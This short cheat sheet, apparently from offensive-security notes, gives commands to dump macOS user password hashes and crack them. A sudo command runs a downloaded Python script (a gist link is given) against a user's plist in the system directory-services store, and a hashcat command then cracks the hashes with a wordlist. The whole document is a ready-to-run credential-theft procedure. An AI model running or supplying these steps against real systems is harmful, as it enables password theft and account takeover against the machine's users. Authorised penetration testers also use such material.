## Dump MacOS password hashes

### Dumping 
`sudo python2 plist2hashcat.py /var/db/dslocal/nodes/Default/users/username.plist`

https://gist.githubusercontent.com/nueh/8252572/raw/1c5992fccf093dcce13572c6980176864edaf816/plist2hashcat.py

Save the output without the leading "user:" (otherwise you'll need to specify --username when running hashcat) to hash.txt

### Cracking

hashcat -a 0 -m 7100 --status -o found.txt hash.txt wordlist.txt